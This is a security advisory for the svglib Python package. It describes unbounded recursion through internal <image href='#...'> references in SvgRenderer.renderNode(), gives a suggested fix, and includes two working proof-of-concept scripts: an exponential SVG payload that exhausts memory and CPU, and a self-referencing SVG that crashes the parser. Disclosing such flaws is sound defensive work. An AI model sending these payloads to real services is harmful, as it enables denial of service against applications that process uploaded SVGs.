---
id: "ghsa-cmj4-5g24-pp37"
title: "GHSA-cmj4-5g24-pp37: svglib: Unbounded Recursive Fragment Expansion and Exponential DoS via Internal <image href=\"#...\"> Vector References in SvgRenderer.renderNode()"
aliases:
  - "GHSA-cmj4-5g24-pp37"
  - "CVE-2026-137952"
order: 79738777
ghsa:
  id: "GHSA-cmj4-5g24-pp37"
  severity: "HIGH"
  published: "2026-12-22T18:37:47Z"
  modified: "2026-12-22T18:37:48Z"
  ecosystems:
    - "PyPI"
  packages:
    - "svglib"
  cwes:
    - "CWE-400"
---

# GHSA-cmj4-5g24-pp37: svglib: Unbounded Recursive Fragment Expansion and Exponential DoS via Internal \<image href="#..."\> Vector References in SvgRenderer.renderNode()

| Field | Value |
| --- | --- |
| Advisory | GHSA-cmj4-5g24-pp37 |
| Aliases | CVE-2026-137952 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-400](https://cwe.mitre.org/data/definitions/400.html) |
| Published | 2026-12-22T18:37:47Z |
| Modified | 2026-12-22T18:37:48Z |
| Reviewed by GitHub | 2026-12-22T18:37:47Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | svglib | introduced 0, fixed 2.5.0 | \<= 2.4.0 |

## Details

##### Summary
In `svglib <= 2.4.0` (`HEAD` commit `b1f78e7`), `SvgRenderer.renderNode()` (`src/svglib/svglib.py:1636-1652`) allows `<image xlink:href="#...">` / `<image href="#...">` elements to resolve and recursively render arbitrary internal document fragments (`self.renderNode(target)`) without enforcing any of the resource limits (`MAX_USE_EXPANSIONS = 1000`, `MAX_USE_CLONED_ELEMENTS = 10000`) or cycle-detection (`self._use_stack`) that were added to `renderUse()` in `2.3.1` (`CVE-2026-132275`).

As a result, an untrusted SVG file using internal `<image href="#...">` references can trigger:
1. **Exponential CPU/Memory Denial of Service (`2^n` Billion-Laughs amplification)** using a tiny (~1.5 KB) DAG of `<g>` and `<image href="#...">` nodes.
2. **Immediate `RecursionError` crash** via a 2-line self-referencing or mutually referencing `<image id="a" href="#a"/>`.

##### Details
When `CVE-2026-132275` was patched in `2.3.1`, expansion counters (`self._use_expansions`, `self._use_cloned_elements`) and a cycle stack (`self._use_stack`) were added exclusively inside `SvgRenderer.renderUse()` (`src/svglib/svglib.py:1654-1710`).

However, just above `renderUse()`, `SvgRenderer.renderNode()` (`src/svglib/svglib.py:1636-1652`) contains a second internal fragment expansion path for `<image>` nodes whose `xlink:href` or `href` starts with `#`:

```python
        elif name == "image":
            href = self.attrConverter.findAttr(node, "xlink:href")
            if not href:
                href = node.attrib.get("href")
            if href and href.startswith("#"):
                ref_id = href[1:]
                target = self.definitions.get(ref_id)
                if target is None and self._root is not None:
                    matches = self._root.xpath(f'.//*[@id="{ref_id}"]')
                    if matches:
                        target = matches[0]
                if target is not None:
                    item = self.renderNode(target)
```

Because this branch calls `self.renderNode(target)` directly:
- It never checks `ref_id in self._use_stack` (allowing infinite recursion on `#a -> #a` or `#a -> #b -> #a`).
- It never increments or checks `self._use_expansions > MAX_USE_EXPANSIONS` or `self._use_cloned_elements > MAX_USE_CLONED_ELEMENTS`.

##### Proof of Concept

###### PoC 1: Exponential `2^n` Billion-Laughs CPU/Memory Exhaustion
```python
import time
from svglib.svglib import svg2rlg
import io

# 18 levels of binary-tree <image href="#gN"/> amplification = 2^18 (262,144) expansions from a 1.6 KB SVG
depth = 18
defs = ['<g id="g0"><rect width="10" height="10"/></g>']
for i in range(1, depth + 1):
    defs.append(f'<g id="g{i}"><image href="#g{i-1}"/><image href="#g{i-1}"/></g>')

svg_payload = f'<svg xmlns="http://www.w3.org/2000/svg"><defs>{"".join(defs)}</defs><image href="#g{depth}"/></svg>'
print(f"Payload size: {len(svg_payload)} bytes")

t0 = time.perf_counter()
drawing = svg2rlg(io.BytesIO(svg_payload.encode()))
print(f"Elapsed: {time.perf_counter() - t0:.2f}s")
```

On `svglib 2.3.1` (`HEAD`), a 1,468-byte SVG (`depth=16`) executes 131,071 recursive `renderNode()` calls in `1.70s` (bypassing `MAX_USE_EXPANSIONS = 1000` by over `130x`), and `depth=22` (~1.9 KB SVG, `8.3 million` expansions) hangs the process and exhausts gigabytes of RAM building nested ReportLab `Group` objects.

###### PoC 2: Unhandled `RecursionError` via Self-Reference
```python
import io
from svglib.svglib import svg2rlg

svg_cycle = b'<svg xmlns="http://www.w3.org/2000/svg"><image id="a" href="#a"/></svg>'
svg2rlg(io.BytesIO(svg_cycle))
```

##### Impact
Any application using `svglib` (`svg2rlg`) to convert user-supplied SVG files into ReportLab drawings or PDFs is vulnerable to remote Denial of Service (CPU freeze, memory exhaustion, or unhandled `RecursionError` crash) via a <2 KB SVG payload.

##### Suggested Fix
Track internal `<image href="#...">` fragment resolutions using `self._use_stack` and `self._use_expansions` (or share a unified fragment-expansion guard between `renderUse()` and the `name == "image"` branch in `renderNode()`).

## References

- WEB: <https://github.com/deeplook/svglib/security/advisories/GHSA-cmj4-5g24-pp37>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-137952>
- WEB: <https://github.com/deeplook/svglib/commit/be3c218c35845acb5ad88cca6352a85b0eaad00e>
- PACKAGE: <https://github.com/deeplook/svglib>
- WEB: <https://github.com/deeplook/svglib/blob/f99f799e6ed5841e3a405d0536a0a79ed991331c/src/svglib/svglib.py#L1427-L1440>
- WEB: <https://github.com/deeplook/svglib/releases/tag/v2.5.0>
- WEB: <https://www.vulncheck.com/advisories/svglib-before-2.5.0-denial-of-service-via-recursive-image-fragment-references>
